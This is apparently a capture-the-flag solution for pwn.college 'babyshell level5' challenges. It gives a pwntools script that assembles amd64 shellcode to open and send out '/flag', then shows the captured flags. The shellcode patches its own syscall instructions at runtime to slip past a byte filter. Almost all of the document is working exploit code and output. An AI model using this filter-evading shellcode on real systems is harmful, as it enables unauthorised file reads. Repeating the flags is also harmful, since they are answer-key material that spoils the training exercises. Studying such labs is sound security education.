## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

sys.stdout.buffer.write(asm("""
    movabs  rbx, 0x11111167616c662f
    shl     rbx, 0x18
    shr     rbx, 0x18
    push    rbx
    
    mov     rdx, 0x1111111111111104
    shl     rdx, 0x38
    shr     rdx, 0x30
    xor     rsi, rsi
    mov     rdi, rsp
    mov     rax, 0x1111111111111102
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x0000000001337052]
    sub     bx,  0xc47a
    mov     [0x0000000001337052], bx
    mov     ecx, ecx
    
    mov     r10, 0x11111111111103e8
    shl     r10, 0x30
    shr     r10, 0x30
    xor     rdx, rdx
    mov     rsi, rax
    mov     rdi, 0x1111111111111101
    shl     rdi, 0x38
    shr     rdi, 0x38
    mov     rax, 0x1111111111111128
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013370a5]
    sub     bx,  0xc47a
    mov     [0x00000000013370a5], bx
    mov     ecx, ecx
    
    xor     rdi, rdi
    mov     rax, 0x111111111111113c
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013370d1]
    sub     bx,  0xc47a
    mov     [0x00000000013370d1], bx
    mov     ecx, ecx    
""", arch="amd64", os="linux"))
```
```bash
python3 babyshell.py | /babyshell_level5_teaching1
# pwn_college{bf8f42737657319d0e249f772b0992cc94be9228}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py | /babyshell_level5_testing1
# pwn_college{e54234a8fd69e08a35d944263758e3ae40c61922}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py | /babyshell_level5_testing2
# pwn_college{959fff3cf011f8f9b6cdccb08c9c1d4fddfb2ab0}
```
</details>